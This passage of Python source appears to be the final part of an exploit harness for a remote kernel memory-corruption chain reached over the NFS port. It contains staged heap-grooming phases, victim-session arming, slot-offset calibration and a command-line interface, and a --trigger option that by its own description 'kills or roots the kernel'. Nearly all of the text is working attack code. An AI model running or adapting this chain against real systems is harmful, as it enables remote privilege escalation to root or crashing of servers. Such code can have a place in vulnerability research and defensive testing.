        while len(self.socks) > keep_until:
            self.socks.pop().close()
            self.temp_conns -= 1

    # -- window-offset calibration (wire only, no kcore) --------------------
    def calibrate_win_off(self):
        """Keep the offset that puts the visible slot records on the 0x60
        grid.  `--win-off auto` only; the default is the measured 80."""
        for off in WIN_OFF_CANDIDATES:
            self.win_off = off
            sid = None
            try:
                sid, c, r = self.new_slot_session(self.p.maxresp_cached,
                                                  self.p.victim_slots,
                                                  "calib_session")
                ident = self.new_ident("c%03d" % self.ident_n)
                self.idents.append(ident)
                self.prime_victim(sid, self.p.victim_slots, ident)
                succ = {i: None for i in range(self.p.victim_slots)}
                self.succm[sid] = succ
                self.pairs[sid] = []
                self.discover(sid, self.p.victim_slots, succ)
                cands = [(w, t) for w, t in sorted(succ.items()) if t is not None]
                if not cands:
                    continue
                self.arm_candidate(sid, cands[0][0])
                blob, _sq = self.do_replay(sid, cands[0][1], Z4.MARKSEQ)
                if blob is None:
                    continue
                geo = Z4.geometry(blob)
                ok = (Z4.grid_ok(geo["records"]) and geo["records"]
                      and Z4.slot_off_ok(geo["succ_off"])
                      and Z4.arm_ok(geo["succ_off"]))
                self.win_off_tried.append(dict(off=off,
                                               records=len(geo["records"]),
                                               succ_off=geo["succ_off"],
                                               ok=bool(ok)))
                self.log("[cal] win_off=%d: %d record(s), succ_off=%#x -> %s",
                         off, len(geo["records"]), geo["succ_off"],
                         "GRID OK" if ok else "rejected")
                if ok:
                    return off
            except (C2.Refuse, Z4.Abort, OSError) as exc:
                self.log("[cal] win_off=%d failed: %s", off, exc)
                self.win_off_tried.append(dict(off=off, why=str(exc)))
            finally:
                if sid is not None:
                    self.disarm_sid(sid)
                    self.unmark_all(sid, self.p.victim_slots)
                self.armed, self.armed_at = None, None
        self.win_off = WIN_OFF
        self.log("[cal] no offset calibrated: keeping the measured %d", WIN_OFF)
        return WIN_OFF

    # -- the attempt -------------------------------------------------------
    def attempt(self, index=0, until="p4"):
        ok, _ = self.step("P0", self.p0, warm=False)
        if not ok:
            return False
        if getattr(self.p, "win_off", WIN_OFF) == "auto":
            self.calibrate_win_off()
        if index == 0 and self.fill_n:
            self.ensure_saturated(why="attempt %d" % index)
        ok, _ = self.step("P5", self.slide_hunt)
        if not ok:
            return False
        if until == "p5":
            return True
        tgt = None
        for va in range(int(getattr(self.p, "victim_attempts", 1) or 1)):
            ok, _ = self.step("P1", self.p1_strict)
            if not ok:
                return False
            ok, _ = self.step("P2", self.p2_anchor, strict=True)
            if not ok:
                self.log("[!] victim %d: no usable anchor (the base vote needs "
                         "the victim's own group_infos in page+1)", va)
                self.disarm_all(quiet=True)
                continue
            ok, _ = self.step("P3", self.p3_arm, strict=True)
            if not ok:
                self.log("[!] victim %d: P3 refused the anchor", va)
                self.disarm_all(quiet=True)
                continue
            if getattr(self.p, "inpage", False):
                ok, trip = self.step("P6-IP", self.inpage_route)
                if ok:
                    self.rd["inpage_triplet"] = dict(
                        A="%#x" % trip["A"], S="%#x" % trip["S"],
                        T="%#x" % trip["T"])
                    return True
                self.log("[!] victim %d: no in-page triplet", va)
                self.disarm_all(quiet=True)
                continue
            self.pre_p4_groom()
            ok, tgt = self.step("P4", self.p4_target, strict=True)
            self.drop_groom(0)          # the page hunt needs no socket
            if not ok or tgt is None:
                self.log("[!] victim %d: no usable watched page", va)
                self.victims.append(self.vsid)
                self.disarm_all(quiet=True)
                tgt = None
                continue
            break
        if tgt is None:
            return False
        if until in ("p4",):
            return True
        ok, _ = self.step("OPEN", self.open_gate)
        if not ok:
            return False
        ok, _ = self.step("P6", self.p6_land, tgt)
        if not ok:
            return False
        want = self.build_layouts(tgt, 0x5A5A)
        ok, _ = self.step("P7", self.p7_reclaim, tgt, want)
        if not ok:
            return False
        data = None
        ok, data = self.step("P8", self.p8_trigger, tgt, want)
        self.rd["pass_"] = bool(data and Z4.MARKER in data)
        return ok and self.rd["pass_"]

    def run(self):
        until = getattr(self.p, "until", "p4")
        try:
            self.attempt(0, until)
        except (C2.Refuse, Z4.Abort, OSError) as exc:
            self.log("[!] ABORT: %s", exc)
            self.rd["error"] = str(exc)
            self.gate("?", False, why=str(exc))
        except BaseException as exc:                        # noqa: BLE001
            self.log("[!] ABORT (unexpected): %r", exc)
            self.rd["error"] = repr(exc)
            self.gate("?", False, why=repr(exc))
        finally:
            self.disarm_all(quiet=True)
            if self.X is not None and not self.rd.get("pass_"):
                self.park("abort with fd X open")
            self.rd["gates"] = self.gates
            self.rd["first_fail"] = self.first_fail()
            self.rd["rpc"] = dict(self.stats)
            self.rd["elapsed"] = round(time.time() - self.t0, 1)
            self.rd["win_off"] = self.win_off
            self.rd["counters"] = dict(
                marks=self.marks, probes=self.probes, arms=self.arms,
                arms_ok=self.arms_ok, arms_fail=self.arms_fail,
                stores_ok=self.stores_ok, stores_10076=self.stores_10076,
                prime_fail=self.prime_fail, reprime_fail=self.reprime_fail,
                fill=len(self.fill_sids), sacrifices=self.sacrifices,
                sacrifice_fail=self.sacrifice_fail,
                filler_marks=self.filler_marks, mapped=len(self.offmap))
            self.rd["page_audits"] = self.page_audits
            self.summary()
        return 0 if self.rd.get("first_fail") is None else 1

    def summary(self):
        Z4.Chain.summary(self)
        c = self.rd.get("counters") or {}
        self.log("  gates: %s", " ".join("%s=%s" % (g["gate"], "ok" if g["ok"]
                                                    else "FAIL")
                                         for g in self.gates))
        self.log("  first failing gate: %s", self.rd.get("first_fail"))
        self.log("  discovery: %d mark(s) -> %d arm(s) OK / %d refused; "
                 "stores OK=%d 10076=%d; primes failed=%d; windows logged=%d",
                 c.get("marks", 0), c.get("arms_ok", 0), c.get("arms_fail", 0),
                 c.get("stores_ok", 0), c.get("stores_10076", 0),
                 c.get("prime_fail", 0), len(self.slide_windows_log))
        if self.page_neg:
            self.log("  page-hunt negative controls (CORRECTED label): %d "
                     "PASSED (both false hypotheses rejected) / %d FAILED -- "
                     "zf_exploit4's own summary calls these 'accepted/rejected'",
                     sum(1 for x in self.page_neg if x["ok"]),
                     sum(1 for x in self.page_neg if not x["ok"]))
        acc = [w for w in self.slide_windows_log if w.get("vote")]
        self.log("  slide windows: %d voted, %d accepted; page1_bytes=%s",
                 len(self.slide_windows_log), len(acc),
                 [w.get("page1_bytes") for w in self.slide_windows_log][:12])


# ---------------------------------------------------------------------------
# params / cli
# ---------------------------------------------------------------------------
def pin_me(want=0, log=print):
    """Pin to ONE CPU without zf_exploit4.pin_self's re-exec.

    Z4.pin_self re-execs `taskset -c N python <Z4.__file__>` -- i.e. it would
    restart *zf_exploit4.py* with this harness's argv (measured: rc=2, its
    argparse usage).  Same policy, no exec: a 1-vCPU guest is already pinned."""
    if want is None or int(want) < 0:
        return dict(cpu=None, how="disabled")
    try:
        mask = os.sched_getaffinity(0)
    except (AttributeError, OSError) as exc:                # noqa: BLE001
        log("[pin] affinity unavailable (%r): unpinned", exc)
        return dict(cpu=None, how="unsupported")
    plan = Z4.pin_plan(mask, want)
    cpu = plan["cpu"]
    plan["before"] = sorted(mask)
    if cpu is not None and not plan["already"]:
        try:
            os.sched_setaffinity(0, {cpu})
            plan["how"] = "sched_setaffinity"
        except OSError as exc:                              # noqa: BLE001
            plan["how"] = "refused:%r" % (exc,)
    log("[pin] cpu=%s how=%s allowed=%s", plan.get("cpu"), plan.get("how"),
        plan.get("before"))
    return plan


def make_p(a):
    kw = dict(pre_spray=a.pre_spray, warmup_sessions=0, groom="page",
              groom_gi_sessions=a.groom_gi_sessions,
              victim_attempts=a.victim_attempts, target_attempts=2,
              slide_victims=a.slide_victims, slide_agree=a.slide_agree,
              slide_groom_conns=a.slide_conns, slide_groom_filps=0,
              hunt_tries=a.hunt_tries, anchor_attempts=16,
              discovery_rounds=2, discovery_marks=48, min_pairs=8,
              open_tries=a.open_tries, pin_cpu=a.pin_cpu,
              temp_conn_cap=a.temp_conn_cap,
              no_trigger=not a.trigger)
    p = Z4.make_params(a.host, a.port, **kw)
    # P6 forge vehicle: 12 slots leave 30 foreign objects in the kmalloc-96
    # page (0-1 disjoint pair, "no usable vehicle left"); 42 slots fill the
    # page like the victim and yield ~41 mark-proven pairs.
    p.vehicle_slots = 42
    # TF-C knobs that are not in zf_exploit4.PARAM_SPEC
    p.fill = a.fill
    p.fill_scan = a.fill_scan
    p.guard = not a.no_guard
    p.sacrifice = not a.no_sacrifice
    p.slide_mode = a.slide_mode
    p.slide_victim_conns = a.slide_victim_conns
    p.victim_rebuilds = a.victim_rebuilds
    p.until = a.until
    p.win_off = ("auto" if a.win_off == "auto" else int(a.win_off, 0))
    p.slide_rule = a.slide_rule
    p.gi_groom = a.gi_groom
    p.slide_anchor_off = int(a.slide_anchor_off, 0)
    p.slide_double = a.slide_double
    p.inpage = bool(a.inpage)
    return p


def main(argv=None):
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("host")
    ap.add_argument("port", type=int, nargs="?", default=2049)
    ap.add_argument("--until", default="p4",
                    choices=("p5", "p4", "p8"),
                    help="p5 = slide only, p4 = P1..P4, p8 = full chain")
    ap.add_argument("--inpage", action="store_true",
                    help="skip P4: read the A/S/T triplet straight from the "
                         "successors' absolute cr_group_info (TF-2 b9 route)")
    ap.add_argument("--trigger", action="store_true",
                    help="allow close(X) at P8 (kills or roots the kernel)")
    ap.add_argument("--smoke", action="store_true",
                    help="P0 + fill + 2 victims + votes, no ballot requirement")
    ap.add_argument("--fill", type=int, default=256)
    ap.add_argument("--fill-scan", type=int, default=4)
    ap.add_argument("--slide-victims", type=int, default=60)
    ap.add_argument("--slide-agree", type=int, default=2)
    ap.add_argument("--slide-mode", default="null", choices=("ident", "null"))
    ap.add_argument("--slide-rule", default="r4x3",
                    help="tf2_slide.py rule (r4x3 measured best)")
    ap.add_argument("--slide-conns", type=int, default=48,
                    help="BIND_CONN transports (TF-D measured 48)")
    ap.add_argument("--slide-double", type=int, default=1,
                    help="1 = also arm 0xE40 (succ 0xF00) for a second window "
                         "of the same victim (same page: correlated)")
    ap.add_argument("--slide-anchor-off", default="0xF00",
                    help="writer page offset of the TOP arm (0xF00 -> succ "
                         "0xF60 -> 4007 B of page+1)")
    ap.add_argument("--slide-victim-conns", type=int, default=48,
                    help="conns bound to the victim session after the arm")
    ap.add_argument("--hunt-tries", type=int, default=4)
    ap.add_argument("--groom-gi-sessions", type=int, default=4)
    ap.add_argument("--gi-groom", type=int, default=0,
                    help="throwaway 42-prime sessions before each victim: "
                         "makes the next group_info page the slot page's "
                         "neighbour (page+1)")
    ap.add_argument("--pre-spray", type=int, default=0)
    ap.add_argument("--victim-rebuilds", type=int, default=3)
    ap.add_argument("--temp-conn-cap", type=int, default=60,
                    help="conns per xprt factor: cap = (threads+3)*N")
    ap.add_argument("--victim-attempts", type=int, default=4,
                    help="P1..P4 victims tried until P4 accepts")
    ap.add_argument("--open-tries", type=int, default=20)
    ap.add_argument("--pin-cpu", type=int, default=0)
    ap.add_argument("--win-off", default="80")
    ap.add_argument("--no-guard", action="store_true")
    ap.add_argument("--no-sacrifice", action="store_true")
    ap.add_argument("--json", metavar="PATH")
    ap.add_argument("--jsonl", metavar="PATH")
    ap.add_argument("--log", metavar="PATH")
    ap.add_argument("--attempt", type=int, default=0)
    a = ap.parse_args(argv)

    lf = open(a.log, "a", buffering=1) if a.log else None

    def log(fmt, *x):
        msg = fmt % x if x else fmt
        print(msg, flush=True)
        if lf:
            lf.write(msg + "\n")

    if a.smoke:
        a.fill = min(a.fill, 128)
        a.slide_victims = 2
        a.slide_agree = 0
        a.until = "p5"
    try:
        import resource
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except Exception:                                       # noqa: BLE001
        pass
    p = make_p(a)
    pin = pin_me(p.pin_cpu, log)
    ch = Chain5(p, log)
    ch.pin = pin
    if a.smoke:
        ch.p.slide_agree = 0
    log("[tf2] host=%s port=%d until=%s fill=%d slide_victims=%d mode=%s "
        "conns=%d agree=%d win_off=%s attempt=%d", a.host, a.port, a.until,
        a.fill, a.slide_victims, a.slide_mode, a.slide_conns, a.slide_agree,
        a.win_off, a.attempt)
    rc = ch.run()
    rec = dict(attempt=a.attempt, ts=time.strftime("%Y-%m-%dT%H:%M:%S"),
               host="%s:%d" % (a.host, a.port), until=a.until,
               slide_mode=a.slide_mode, slide_conns=a.slide_conns,
               fill=a.fill, slide_victims=a.slide_victims, rc=rc,
               gates=ch.gates, first_fail=ch.first_fail(),
               phases=ch.rd.get("phases", {}), counters=ch.rd.get("counters"),
               page_audits=ch.page_audits,
               windows=ch.slide_windows_log,
               rpc=ch.rd.get("rpc"), elapsed=ch.rd.get("elapsed"),
               win_off=ch.rd.get("win_off"), error=ch.rd.get("error"),
               pass_=bool(ch.rd.get("pass_")), pin=pin)
    if a.json:
        with open(a.json, "w") as fh:
            json.dump(rec, fh, indent=1, default=str)
    if a.jsonl:
        with open(a.jsonl, "a") as fh:
            fh.write(json.dumps(rec, default=str) + "\n")
    log("[tf2] attempt %d: first_fail=%s gates=%s", a.attempt,
        rec["first_fail"],
        "".join("+" if g["ok"] else "-" for g in ch.gates))
    if lf:
        lf.close()
    return rc

if __name__ == "__main__":
    sys.exit(main())
